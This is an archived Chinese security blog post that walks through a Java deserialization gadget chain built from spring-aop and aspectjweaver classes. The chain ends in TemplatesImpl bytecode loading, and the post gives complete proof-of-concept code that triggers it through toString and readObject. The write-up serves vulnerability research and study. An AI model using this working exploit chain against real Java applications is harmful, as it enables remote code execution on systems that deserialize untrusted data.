---
title: SpringAop链
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/09/30/SpringAop%E9%93%BE
published_at: '2025-09-30'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- SpringAop
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:f4031e90ef0e248aa3801a189216f96bb097d1ef70e6680a79ed010b1e76e665
---

> **原文标题**：SpringAop链
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/09/30/SpringAop%E9%93%BE>
> **发布日期**：2025-09-30 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[Java ↗](/categories/Java/)

ON THIS PAGE

发布2025.09.30

更新2025.09.30

阅读**约 4 分钟**

标签**1**

## 前言

前面学习Hessian反序列化时，发现只有Rome反序列化这一条链是我学习过的，现在来补一补没有学过的链子

## 环境搭建

该链依赖于`spring-aop`和`aspectjweaver`两个包，在pom.xml文件中导入以下依赖

或者在springboot的`spring-boot-starter-aop`中自带这两个依赖

```xml
<dependency>
  <groupId>org.springframework</groupId>
  <artifactId>spring-aop</artifactId>
  <version>5.3.19</version>
</dependency>
<dependency>
  <groupId>org.aspectj</groupId>
  <artifactId>aspectjweaver</artifactId>
  <version>1.9.8</version>
</dependency>
```

## 反序列化链

### 反序列化链分析

该反序列化链的sink点在`AbstractAspectJAdvice#invokeAdviceMethodWithGivenArgs`方法中，这里可以看到很标准的反射调用方法的代码，方法、对象、参数都是我们可控的

![SpringAop链](./images/01.webp)

但是该类是一个抽象类，我们无法将他实例化，且该方法为`protected`，我们要找到有个可以调用该方法的地方

我们找到了`AspectJAroundAdvice`类，他继承了`AbstractAspectJAdvice`类

![SpringAop链](./images/02.webp)

且`AspectJAroundAdvice#invoke`方法可以调用`invokeAdviceMethodWithGivenArgs`方法

![SpringAop链](./images/03.webp)

![SpringAop链](./images/04.webp)

`AspectJAroundAdvice#invoke`接受参数为`MethodInvocation`，而`ReflectiveMethodInvocation#proceed`这里调用了`invoke`方法，interceptorOrInterceptionAdvice可控，同时传入的参数也可以对应上

![SpringAop链](./images/05.webp)

`ReflectiveMethodInvocation`并没有继承`Serializable`接口，因此需要找到一个实例化的地方

![SpringAop链](./images/06.webp)

最终在`JdkDynamicAopProxy#invoke`中找到`ReflectiveMethodInvocation`的实例化，且调用了`proceed`方法

`JdkDynamicAopProxy`是一个动态代理，在**调用接口中声明的方法**时，就会触发invoke方法，从而触发我们的payload

![SpringAop链](./images/07.webp)

### 从零开始的构造POC生活

链尾就是`TemplatesImpl`动态加载字节码，这里就不多说了

```java
public static void main(String[] args) throws Exception{
    byte[] bytes = Files.readAllBytes(Paths.get("target/classes/com/AOP/Calc.class"));
    TemplatesImpl templates = new TemplatesImpl();
    setField(templates,"_bytecodes",new byte[][]{bytes});
    setField(templates,"_name","CurlySean");
    setField(templates,"_tfactory",new TransformerFactoryImpl());

    templates.newTransformer();
}
```

下一步我们就要通过`AbstractAspectJAdvice#invokeAdviceMethodWithGivenArgs`方法，来调用`templates.newTransformer()`

首先通过反射将`SingletonAspectInstanceFactory`中的实例改为我们的恶意`TemplatesImpl`对象，然后传入`newTransformer`方法和`templates`实例，来构造`AspectJAroundAdvice`类，调用`invokeAdviceMethodWithGivenArgs`即可打通

```java
public static void main(String[] args) throws Exception{
        byte[] bytes = Files.readAllBytes(Paths.get("target/classes/com/AOP/Calc.class"));
        TemplatesImpl templates = new TemplatesImpl();
        setField(templates,"_bytecodes",new byte[][]{bytes});
        setField(templates,"_name","CurlySean");
        setField(templates,"_tfactory",new TransformerFactoryImpl());

//        templates.newTransformer();

        Method newTransformer = templates.getClass().getDeclaredMethod("newTransformer");
        AspectJExpressionPointcut aspectJExpressionPointcut = new AspectJExpressionPointcut();
        SingletonAspectInstanceFactory singletonAspectInstanceFactory = new SingletonAspectInstanceFactory(templates.getClass());
        setField(singletonAspectInstanceFactory,"aspectInstance" ,templates);

        AspectJAroundAdvice aspectJAroundAdvice = new AspectJAroundAdvice(newTransformer, aspectJExpressionPointcut, singletonAspectInstanceFactory);

        Method invokeAdviceMethodWithGivenArgs = AbstractAspectJAdvice.class.getDeclaredMethod("invokeAdviceMethodWithGivenArgs",Object[].class);
        invokeAdviceMethodWithGivenArgs.setAccessible(true);
        invokeAdviceMethodWithGivenArgs.invoke(aspectJAroundAdvice,new Object[]{null});
    }
```

想要调用`AbstractAspectJAdvice#invokeAdviceMethodWithGivenArgs`，我们需要用到`AspectJAroundAdvice#invoke`方法

![SpringAop链](./images/08.webp)

![SpringAop链](./images/09.webp)

在我们不做其他赋值操作时，我们这里的`this.aspectJAdviceMethod.getParameterCount`为`0`，actualArgs就为null，可以成功调用`newTransformer`无参方法

![SpringAop链](./images/10.webp)

调用`AspectJAroundAdvice#invoke`需要用到`ReflectiveMethodInvocation#proceed`方法，其中`interceptorsAndDynamicMethodMatchers`为我们的可控参数，且`invoke`方法处传入值的类也符合`AspectJAroundAdvice#invoke`方法接受参数类型

![SpringAop链](./images/11.webp)

之前我们说到`ReflectiveMethodInvocation`并没有继承`Serializable`接口，因此需要`JdkDynamicAopProxy#invoke`方法，其中`chain`参数就是我们所需可控的`interceptorsAndDynamicMethodMatchers`参数

而`chain`是从`this.advised`中获取的，因此我们需要对`advised`参数进行赋值

![SpringAop链](./images/12.webp)

![SpringAop链](./images/13.webp)

到这里我们只需要调用动态代理的特定方法，就可以走到`JdkDynamicAopProxy#invoke`方法中，有一点需要注意的是，在其构造方法中，如果以下两个条件都不满足，则会抛出异常（当然如果我们想打通这条链子的话，是必须要对`advised`进行赋值的，这里只是说在自行调试过程中的问题）

![SpringAop链](./images/14.webp)

要触发`JdkDynamicAopProxy#invoke`，就得把`JdkDynamicAopProxy`作为`InvocationHandler`去创建一个动态代理

因为`JdkDynamicAopProxy`代理的是 `AdvisedSupport`类，因此我们的接口也应该传`AdvisedSupport`的接口，也就是`Advised`

![SpringAop链](./images/15.webp)

我们知道在Java 动态代理中，只有接口中声明的方法 被代理调用时，才会触发到代理类的`invoke`方法，当我尝试调用接口中声明的方法尝试触发反序列化链时方法时，却发现没有成功

主要原因在`JdkDynamicAopProxy#invoke`中的这个部分，这里的逻辑是：**判断当前是否在不透明代理上调用 Advised 接口的方法**

那我们调用`Advised`接口的方法，就会提前return，不调用又无法触发`invoke`方法，该怎么解决呢？

![SpringAop链](./images/16.webp)

> JDK 动态代理自动处理了 Object 类中的某些方法
>
> 虽然 toString() 并不在接口中声明，但 JDK 动态代理机制对以下三个方法进行了特殊处理：toString、hashCode、equals
>
> 这三个方法被认为是“基础方法”，代理对象内部做了特殊适配

因此我们可以使用`toString`、`hashCode`、`equals`三个方法来触发`invoke`，但是对于`equls`方法和`hashCode`方法，也会提前return，因此可以利用的只有`toString`方法

![SpringAop链](./images/17.webp)

最终我们的Poc是这样的，可以通过`toString`直接触发，也可以包装一个readObject反序列化触发

```java
public class AopPoc {
    public static void main(String[] args) throws Exception{
        byte[] bytes = Files.readAllBytes(Paths.get("target/classes/com/AOP/Calc.class"));
        TemplatesImpl templates = new TemplatesImpl();
        setField(templates,"_bytecodes",new byte[][]{bytes});
        setField(templates,"_name","CurlySean");
        setField(templates,"_tfactory",new TransformerFactoryImpl());

//        templates.newTransformer();

        Method newTransformer = templates.getClass().getDeclaredMethod("newTransformer");
        AspectJExpressionPointcut aspectJExpressionPointcut = new AspectJExpressionPointcut();
        SingletonAspectInstanceFactory singletonAspectInstanceFactory = new SingletonAspectInstanceFactory(templates.getClass());
        setField(singletonAspectInstanceFactory,"aspectInstance" ,templates);

        AspectJAroundAdvice aspectJAroundAdvice = new AspectJAroundAdvice(newTransformer, aspectJExpressionPointcut, singletonAspectInstanceFactory);

//        Method invokeAdviceMethodWithGivenArgs = AbstractAspectJAdvice.class.getDeclaredMethod("invokeAdviceMethodWithGivenArgs",Object[].class);
//        invokeAdviceMethodWithGivenArgs.setAccessible(true);
//        invokeAdviceMethodWithGivenArgs.invoke(aspectJAroundAdvice,new Object[]{null});

        AdvisedSupport advisedSupport = new AdvisedSupport();
        advisedSupport.addAdvice(aspectJAroundAdvice);
        Class proxyClass = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy");
        Constructor jdkDynamicAopProxyClassConstructor = proxyClass.getDeclaredConstructor(AdvisedSupport.class);
        jdkDynamicAopProxyClassConstructor.setAccessible(true);
        Object proxyInstance = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(), new Class[]{Advised.class}, (InvocationHandler) jdkDynamicAopProxyClassConstructor.newInstance(advisedSupport));

//        proxyInstance.toString();

        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException("proxyInstance");
        setField(badAttributeValueExpException,"val",proxyInstance);
        serialize(badAttributeValueExpException);
        unserialize("ser.bin");
    }

    public static void setField(Object obj , String field, Object value) throws IllegalAccessException, NoSuchFieldException {
        Class objClass = obj.getClass();
        Field objField = objClass.getDeclaredField(field);
        objField.setAccessible(true);
        objField.set(obj,value);
    }

    public static void serialize(Object obj) throws Exception
    {
        java.io.FileOutputStream fos = new java.io.FileOutputStream("ser.bin");
        java.io.ObjectOutputStream oos = new java.io.ObjectOutputStream(fos);
        oos.writeObject(obj);
        oos.close();
    }
    public static Object unserialize(String Filename) throws IOException, ClassNotFoundException
    {
        java.io.FileInputStream fis = new java.io.FileInputStream(Filename);
        java.io.ObjectInputStream ois = new java.io.ObjectInputStream(fis);
        Object obj = ois.readObject();
        ois.close();
        return obj;
    }
}
```

[# SpringAop](/tags/SpringAop/)

[更新一篇
**Nacos历史漏洞**](/2025/11/10/Nacos%E5%8E%86%E5%8F%B2%E6%BC%8F%E6%B4%9E/)
[更早一篇
**Hessian反序列化**](/2025/09/30/Hessian%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)
